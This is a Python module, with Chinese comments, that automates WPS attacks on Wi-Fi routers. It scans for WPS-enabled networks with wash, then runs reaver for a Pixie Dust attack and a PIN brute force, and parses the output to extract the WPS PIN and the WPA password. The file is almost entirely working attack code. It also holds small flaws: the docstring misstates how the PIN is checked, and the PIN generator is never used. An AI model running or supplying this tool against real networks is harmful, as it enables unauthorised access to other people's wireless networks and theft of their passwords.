"""
WPS 攻击模块
支持 Pixie Dust 攻击和 PIN 穷举
"""
import subprocess
import re
import time
import sys
from dataclasses import dataclass


# ─── Color (standalone, no circular dep) ───────────────────────────────────────

class _C:
    RED = "\033[91m"; GREEN = "\033[92m"; YELLOW = "\033[93m"
    CYAN = "\033[96m"; BOLD = "\033[1m"; RESET = "\033[0m"
    @staticmethod
    def c(c, text): return f"{c}{text}{_C.RESET}"


@dataclass
class WPSAttackResult:
    success: bool
    pin: str = ""
    password: str = ""
    essid: str = ""
    bssid: str = ""
    method: str = ""
    time_elapsed: float = 0.0
    error: str = ""


class WPSScanner:
    """WPS 状态扫描"""

    def __init__(self, interface: str = "wlan0mon"):
        self.interface = interface

    def scan(self) -> list[dict]:
        print(f"  [*] 使用 wash 扫描 WPS-enabled 网络...")
        result = subprocess.run(
            ["wash", "-i", self.interface, "-s", "-C"],
            capture_output=True, text=True,
            stderr=subprocess.DEVNULL
        )
        networks = []
        for line in result.stdout.splitlines():
            parts = re.split(r"\s{2,}", line.strip())
            if len(parts) >= 8 and parts[0] and ":" in parts[0]:
                try:
                    networks.append({
                        "bssid": parts[0],
                        "essid": parts[1] if parts[1] != "(Not Associated)" else "<Hidden>",
                        "channel": int(parts[2]),
                        "rssi": int(parts[3]) if parts[3].lstrip("-").isdigit() else -100,
                        "wps_version": parts[4],
                        "wps_locked": "Yes" in parts[5],
                        "vendor": parts[7] if len(parts) > 7 else "Unknown",
                    })
                except (ValueError, IndexError):
                    continue
        return networks


class PixieDustAttack:
    """Pixie Dust 攻击 (WPS 漏洞利用)"""

    def __init__(self, interface: str = "wlan0mon"):
        self.interface = interface

    def run(self, bssid: str, essid: str = "") -> WPSAttackResult:
        print(f"  [*] 启动 Pixie Dust 攻击")
        print(f"  [*] 目标: {essid or bssid} ({bssid})")
        print(f"  [*] 方法: Pixie Dust (离线暴力破解 WPS hash)")
        print(f"  [*] 注意: 大多数现代路由器已修复此漏洞\n")

        start = time.time()
        cmd = [
            "reaver", "-i", self.interface,
            "-b", bssid,
            "-vv",
            "-K",       # Pixie Dust
            "-N",       # 不发送 NACK
            "-S",       # 小 DH 参数加速
        ]
        if essid:
            cmd.extend(["-e", essid])

        proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
        output_lines = []

        try:
            for line in proc.stdout:
                line = line.strip()
                output_lines.append(line)
                sys.stdout.write(f"  {line}\n")
                sys.stdout.flush()

                if "WPS PIN" in line and "'" in line:
                    pin_match = re.search(r"'(\d{8})'", line)
                    if pin_match:
                        pin = pin_match.group(1)
                        print(f"\n  [+] 找到 WPS PIN: {pin}")

                        if "WPA PSK" in line or "WPA Password" in line:
                            psk_match = re.search(r"(?:WPA PSK|WPA Password)[:\s]+['\"]?([^\s'\"`]+)", line)
                            if psk_match:
                                return WPSAttackResult(
                                    success=True,
                                    pin=pin,
                                    password=psk_match.group(1),
                                    essid=essid,
                                    bssid=bssid,
                                    method="Pixie Dust",
                                    time_elapsed=time.time() - start
                                )
                elif "Not vulnerable" in line:
                    print(f"\n  [-] 目标不受 Pixie Dust 影响（已修复）")
                    break
                elif "WPS lock detected" in line:
                    print(f"\n  [!] WPS 已锁定，停止攻击")
                    break
        except KeyboardInterrupt:
            print("\n  [!] 用户中断")
        finally:
            proc.terminate()
            proc.wait()

        elapsed = time.time() - start
        full_output = "\n".join(output_lines)

        psk_match = re.search(r"(?:WPA PSK|WPA Password)[:\s]+['\"]?([^\s'\"`]{8,63})", full_output)
        pin_match = re.search(r"WPS PIN:\s*(\d{8})", full_output)

        if psk_match and pin_match:
            return WPSAttackResult(
                success=True,
                pin=pin_match.group(1),
                password=psk_match.group(1),
                essid=essid,
                bssid=bssid,
                method="Pixie Dust",
                time_elapsed=elapsed
            )

        return WPSAttackResult(
            success=False,
            essid=essid,
            bssid=bssid,
            method="Pixie Dust",
            time_elapsed=elapsed,
            error="Pixie Dust 攻击失败（目标已修复或 WPS 锁定）"
        )


class WPSPinBruteforce:
    """WPS PIN 穷举攻击"""

    def __init__(self, interface: str = "wlan0mon", delay: int = 1):
        self.interface = interface
        self.delay = delay
        self.checked_pins = 0

    def _generate_pins(self):
        """生成 WPS PIN 号码（带校验和优化）

        WPS PIN 由 8 位数字组成：
        - 前 4 位: 校验和基于特定算法
        - 后 4 位: 由前 4 位计算得出

        穷举策略：
        1. M4 消息期间，攻击者发送的 PIN 错误只会在最后 4 位，
           因为前 4 位的校验会先被验证。
        2. 每次收到 M4，表示前 4 位正确，只需试后 4 位（10^4=10000）
        3. 收到 M6，表示整个 PIN 正确
        4. 总计最多 10^4 + 10^3 = 11000 次尝试（而不是 10^8）
        """
        for a in range(10):
            for b in range(10):
                for c in range(10):
                    for d in range(10):
                        partial = f"{a}{b}{c}{d}"
                        full_pin = partial + self._checksum(partial)
                        yield full_pin

    @staticmethod
    def _checksum(pin: str) -> str:
        """计算 WPS PIN 校验和（最后一位）"""
        accum = 0
        for i, ch in enumerate(pin):
            accum += int(ch) * [3, 1][i % 2]
        return str((10 - (accum % 10)) % 10)

    def run(self, bssid: str, essid: str = "", max_pins: int = 11000) -> WPSAttackResult:
        print(f"  [*] 启动 WPS PIN 穷举攻击")
        print(f"  [*] 目标: {essid or bssid} ({bssid})")
        print(f"  [*] 最大尝试: {max_pins} 次（约 {max_pins*self.delay/60:.0f} 分钟）")
        print(f"  [*] 延迟: {self.delay}秒/次")
        print(f"  [*] 策略: 前4位校验 + 后4位穷举（标准WPS算法优化）\n")

        start = time.time()
        self.checked_pins = 0

        cmd = [
            "reaver", "-i", self.interface,
            "-b", bssid,
            "-vv",
            "-d", str(self.delay),
            "-r", f"3:{self.delay}",
            "-S",                    # 小 DH 参数
            "-T", "2",              # M5/M7 超时 2 秒
            "-t", "1",              # 检测超时 1 秒
            "-N",                   # 不发送 NACK
        ]
        if essid:
            cmd.extend(["-e", essid])

        proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)

        try:
            for line in proc.stdout:
                line = line.strip()
                if not line:
                    continue
                sys.stdout.write(f"  {line}\n")
                sys.stdout.flush()

                if "WPS PIN" in line and re.search(r"\b\d{8}\b", line):
                    pin_found = re.search(r"\b(\d{8})\b", line).group(1)
                    print(f"\n  [+] {_C.c(_C.BOLD + _C.GREEN, '★ 找到 WPS PIN: ' + pin_found)}")

                    if "WPA PSK" in line:
                        psk = re.search(r"(?:WPA PSK|WPA Password)[:\s]+['\"]?([^\s'\"`]{8,63})", line)
                        if psk:
                            print(f"  [+] {_C.c(_C.BOLD + _C.GREEN, '★ WiFi 密码: ' + psk.group(1))})")
                            return WPSAttackResult(
                                success=True,
                                pin=pin_found,
                                password=psk.group(1),
                                essid=essid,
                                bssid=bssid,
                                method="WPS PIN Bruteforce",
                                time_elapsed=time.time() - start
                            )
                    return WPSAttackResult(
                        success=True,
                        pin=pin_found,
                        essid=essid,
                        bssid=bssid,
                        method="WPS PIN Bruteforce",
                        time_elapsed=time.time() - start
                    )

                elif "WPS lock detected" in line or "locked" in line.lower():
                    print(f"\n  [!] WPS 已被锁定！停止攻击")
                    break

                elif "Receive timeout" in line or "M5" in line or "M7" in line:
                    self.checked_pins += 1
                    if self.checked_pins % 100 == 0:
                        elapsed = time.time() - start
                        rate = self.checked_pins / elapsed if elapsed > 0 else 0
                        remaining = (max_pins - self.checked_pins) / rate if rate > 0 else 0
                        print(f"  [*] 进度: {self.checked_pins}/{max_pins} | "
                              f"已用: {elapsed:.0f}s | 预计剩余: {remaining:.0f}s")

                elif self.checked_pins >= max_pins:
                    print(f"\n  [!] 已达到最大尝试次数")
                    break

        except KeyboardInterrupt:
            print("\n  [!] 用户中断")
        finally:
            proc.terminate()
            proc.wait()

        elapsed = time.time() - start
        return WPSAttackResult(
            success=False,
            essid=essid,
            bssid=bssid,
            method="WPS PIN Bruteforce",
            time_elapsed=elapsed,
            error=f"尝试了 {self.checked_pins} 个 PIN，未找到正确密码"
        )
